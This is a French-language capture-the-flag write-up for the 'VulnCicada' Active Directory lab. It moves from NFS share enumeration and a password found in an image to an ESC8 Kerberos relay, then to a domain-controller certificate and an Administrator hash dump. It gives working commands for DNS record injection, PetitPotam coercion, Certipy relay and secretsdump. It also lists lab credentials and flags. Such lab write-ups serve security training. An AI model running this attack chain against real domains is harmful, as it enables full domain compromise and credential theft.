---
notion-id: 35c6d9cb-8f14-800e-9e27-fa1c1ad614f3
---
contexte: VulnCicada is a Medium Windows Active Directory machine that involves discovering a password inside an image on a public share. With that password an attacker is able to discover that the machine is vulnerable to ESC8 and can use Kerberos relaying to bypass self-relay restrictions in order to get a certificate as the machine account itself. With this new certificate, we are able to dump the hashes of the `Administrator` user and thus compromise the whole domain.

ip:10.129.234.48

export target=10.129.234.48

### Nmap

```php
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: IIS Windows Server
| http-methods: 
|   Supported Methods: OPTIONS TRACE GET HEAD POST
|_  Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-05-10 23:46:15Z)
111/tcp   open  rpcbind       2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/tcp6  rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  2,3,4        111/udp6  rpcbind
|   100003  2,3         2049/udp   nfs
|   100003  2,3         2049/udp6  nfs
|   100003  2,3,4       2049/tcp   nfs
|   100003  2,3,4       2049/tcp6  nfs
|   100005  1,2,3       2049/tcp   mountd
|   100005  1,2,3       2049/tcp6  mountd
|   100005  1,2,3       2049/udp   mountd
|   100005  1,2,3       2049/udp6  mountd
|   100021  1,2,3,4     2049/tcp   nlockmgr
|   100021  1,2,3,4     2049/tcp6  nlockmgr
|   100021  1,2,3,4     2049/udp   nlockmgr
|   100021  1,2,3,4     2049/udp6  nlockmgr
|   100024  1           2049/tcp   status
|   100024  1           2049/tcp6  status
|   100024  1           2049/udp   status
|_  100024  1           2049/udp6  status
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC-JPQ225.cicada.vl
| Issuer: commonName=cicada-DC-JPQ225-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-10T23:27:33
| Not valid after:  2027-05-10T23:27:33
| MD5:   cefcfad4f97c0e614dc9071ff756047a
|_SHA-1: 64175530a9c60de2c314a1badf07538ef672fb96
|_ssl-date: TLS randomness does not represent time
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC-JPQ225.cicada.vl
| Issuer: commonName=cicada-DC-JPQ225-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-10T23:27:33
| Not valid after:  2027-05-10T23:27:33
| MD5:   cefcfad4f97c0e614dc9071ff756047a
|_SHA-1: 64175530a9c60de2c314a1badf07538ef672fb96
|_ssl-date: TLS randomness does not represent time
2049/tcp  open  mountd        1-3 (RPC #100005)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC-JPQ225.cicada.vl
| Issuer: commonName=cicada-DC-JPQ225-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-10T23:27:33
| Not valid after:  2027-05-10T23:27:33
| MD5:   cefcfad4f97c0e614dc9071ff756047a
|_SHA-1: 64175530a9c60de2c314a1badf07538ef672fb96
|_ssl-date: TLS randomness does not represent time
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: cicada.vl0., Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1::<unsupported>, DNS:DC-JPQ225.cicada.vl
| Issuer: commonName=cicada-DC-JPQ225-CA
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-10T23:27:33
| Not valid after:  2027-05-10T23:27:33
| MD5:   cefcfad4f97c0e614dc9071ff756047a
|_SHA-1: 64175530a9c60de2c314a1badf07538ef672fb96
|_ssl-date: TLS randomness does not represent time
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC-JPQ225.cicada.vl
| Issuer: commonName=DC-JPQ225.cicada.vl
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-09T23:35:26
| Not valid after:  2026-11-08T23:35:26
| MD5:   a748b87d5265cc0f485f2b067cd4e124
|_SHA-1: 222ad73ffc186a03c5eebeb36487acb29244ea20
|_ssl-date: 2026-05-10T23:47:51+00:00; +3s from scanner time.
9389/tcp  open  mc-nmf        .NET Message Framing
49470/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49471/tcp open  msrpc         Microsoft Windows RPC
49495/tcp open  msrpc         Microsoft Windows RPC
49576/tcp open  msrpc         Microsoft Windows RPC
49664/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
50033/tcp open  msrpc         Microsoft Windows RPC
50272/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: DC-JPQ225; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: 2s, deviation: 0s, median: 2s
| smb2-time: 
|   date: 2026-05-10T23:47:13
|_  start_date: N/A
| smb2-security-mode: 
|   311: 
|_    Message signing enabled and required

NSE: Script Post-scanning.
Initiating NSE at 00:49
Completed NSE at 00:49, 0.00s elapsed
Initiating NSE at 00:49
Completed NSE at 00:49, 0.00s elapsed
Initiating NSE at 00:49
Completed NSE at 00:49, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 344.69 seconds
           Raw packets sent: 131130 (5.770MB) | Rcvd: 108 (4.752KB)

```

```php
echo "10.129.234.48 cicada.vl DC-JPQ225.cicada.vl DC-JPQ225"| sudo tee -a /etc/hosts
```

port ouvert qu’on veut explorer: 

- 80: web
- 2049 :mountd : NFS
- 88: Kerberos
- 445: smb
- 3268:ldap

Avant de commencer il est crucial de syncroniser l’hologe de notre machine avec la cible pour éviter tout problème de connexion lors des requêtes

```php
date 
sudo timedatectl set-ntp off 
sudo rdate -n 10.129.252.238
```

- Nous commençons par HTTP, SMB et NFS. N'ayant pas d'identifiants de départ, nous testons ces services en tant qu'utilisateur anonymous/guest.

```php
ffuf -u http://$target/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
```

- Cette exploitation ne nous conduit pas à grande chose
- Ensuite, nous essayons NFS qui fonctionne en traitant les répertoires partagés comme des disques locaux ; nous devons donc utiliser des commandes telles que showmount, mount, etc.

```php
#Lister les partages exposés
showmount -e cicada.vl
```

![](images/image-46.png)

Le partage /profiles est exposés et accessible à tous. On va donc le monter

```php
sudo mount -t nfs -o rw cicada.vl:/profiles /mnt
sudo tree /mnt
```

![](images/image-47.png)

- Nous trouvons un certain nombre de répertoires en fonction des noms d'utilisateur, nous pouvons les conserver pour la préparation par force brute
- Aussi deux images que nous allons explorer

```php
cp /mnt/Administrator/vacation.png .
cp /mnt/Rosie.Powell/marketing.png .
sudo cp /mnt/Rosie.Powell/marketing.png .
sudo umount /mnt
```

Explorer les images

```php
sudo xdg-open image.png
```

![](images/image-48.png)

![](images/image-49.png)

On tombe sur un mot de passe **Cicada123**. On va donc utiliser notre fichier users.txt pour voir à qui appartient ce mot de passe

![](images/image-50.png)

Il appartient donc à l’users Rosie.Powell

NB: active l'authentification **Kerberos** à la place de NTLM

- Listons les partages avec ce dernier

![](images/image-51.png)

Le partage CertEnroll nous interresse, exporons le voir. 

- Il n’arrive pas à avoir accès
- Alors demendons un TGT auprès du KDC
![](images/image-52.png)
- Exportons le cache

```php
KRB5CCNAME=Rosie.ccache smbclient.py -k DC-JPQ225.cicada.vl 
```

Et maintenant qu’on a le shell, explorons les partages

```php
use Profiles$
ls
cd Rosie.Powell
ls
use CertEnroll
ls
exit
```

![](images/image-53.png)

- Profile$ contient la liste des users comme vu précedemment
- CertEnroll affiche une liste des certificats révoqués qui ne peuvent plus être utilisés

### AD CS Enumération 

- Nous allons utiliser Certipy avec les identifiants de Rosie pour trouver un modèle de certificat vulnérable.

```php
certipy-ad find -target DC-JPQ225.cicada.vl -u Rosie.Powell@cicada.vl -p 'Cicada123' -vulnerable -stdout -k
```

![](images/image-54.png)

- Certipy a trouvé la CA **cicada-DC-JPQ225-CA** et détecté la vulnérabilité **ESC8** : le Web Enrollment est activé en HTTP non chiffré, ce qui permet de faire un **NTLM relay** vers l'interface HTTP de l'AD CS. Nous l'utiliserons pour obtenir un certificat pour le compte du contrôleur de domaine, ce qui nous permettra d'usurper son identité et d'obtenir les privilèges d'administrateur de domaine.
	- Ajouter une entrée DNS à l'hôte d'attaque avec un nom d'enregistrement spécialement conçu.
	- Forcer le contrôleur de domaine à envoyer des demandes d'authentification
	-  L'attaquant le relaie
	- Certificat AD CS délivré
	- L'attaquant en abuse
- d

```php
certipy-ad relay -target 'http://dc-jpq225.cicada.vl/' -template DomainController -subject CN=DC-JPQ225,CN=Computer,DC=cicada,DC=vl   
```

![](images/image-55.png)

- Ensuite, nous utilisons bloodyAD pour ajouter un enregistrement DNS sur l'adresse IP cible à notre adresse IP.

```php
bloodyAD -u 'Rosie.Powell' -p 'Cicada123' -d cicada.vl -k --host DC-JPQ225.cicada.vl add dnsRecord DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA 10.10.14.57
```

![](images/image-56.png)

- Ensuite, nous forçons le contrôleur de domaine à s'authentifier.

```php
netexec smb DC-JPQ225.cicada.vl  -u 'Rosie.Powell' -p 'Cicada123' -k -M coerce_plus -o LISTENER=DC-JPQ2251UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAYBAAAA METHOD=PetitPotam
```

| Option | Rôle |
| --- | --- |
| `-M coerce_plus` | Module netexec qui regroupe plusieurs techniques de coercion |
| `LISTENER=DC-JPQ2251UW...` | Le faux DNS record créé avant → pointe vers ma machine |
| `METHOD=PetitPotam` | Technique utilisée pour forcer l'authentification |

![](images/image-57.png)

PetitPotam: Exploit qui abuse de l'interface **MS-EFSRPC** (Encrypting File System Remote Protocol) pour forcer une machine Windows à s'authentifier en NTLM vers une cible arbitraire — sans avoir besoin d'être admin.

![](images/image-58.png)

- Le résultat est un certificat qui peut être utilisé pour l'authentification en tant que contrôleur de domaine.
- Nous allons à présent utiliser le dc-jpq225.pfx pour obtenir le **TGT + hash NT** du DC :

```php
certipy-ad auth -pfx dc-jpq225.pfx -dc-ip $target
```

![](images/image-59.png)

- Nous pouvons utiliser le ticket pour extraire le hachage de l'administrateur.

```php
KRB5CCNAME=dc-jpq225.ccache secretsdump.py -k -no-pass cicada.vl/dc-jpq225\$@dc-jpq225.cicada.vl -just-dc-user administrator
```

![](images/image-60.png)

- On se connecte 

![](images/image-61.png)

Et voilà

![](images/image-62.png)

on a nos deux flag

root:164daf6f62c61d8094e78afb1a00072d

user:e1c9ce0b758f036ddf70f095bd64acba

![](images/image-63.png)
